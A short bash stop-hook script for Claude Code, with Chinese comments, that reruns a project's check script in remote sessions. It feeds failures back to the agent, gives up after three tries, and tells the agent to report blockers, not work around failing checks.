#!/bin/bash
# .claude/hooks/on-stop.sh

# 仅在云端会话中执行此操作
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# 你的检查已通过，Claude 可以停止
if bash scripts/check.sh > /tmp/check.log 2>&1 < /dev/null; then
  rm -f /tmp/check.tries; exit 0
fi

# 三次尝试后仍然失败，因此让 Claude 停止
echo try >> /tmp/check.tries
if [ "$(wc -l < /tmp/check.tries)" -gt 3 ]; then
  rm -f /tmp/check.tries
  echo '{"systemMessage": "scripts/check.sh is still failing after three tries"}'
  exit 0
fi

# 向 Claude 展示失败信息，并将其发回
echo "scripts/check.sh failed:" >&2
tail -n 80 /tmp/check.log | tail -c 8000 >&2
echo "If a check is wrong or you can't reach something, don't work around it. Say what's blocking you." >&2
echo "Checks failed"
exit 2
~~~
```

你也可以查看我们[文档中的最佳实践](https://code.claude.com/docs/en/best-practices)，或观看[我的演讲](https://youtu.be/vlfCjWuv4es)，了解相关内容。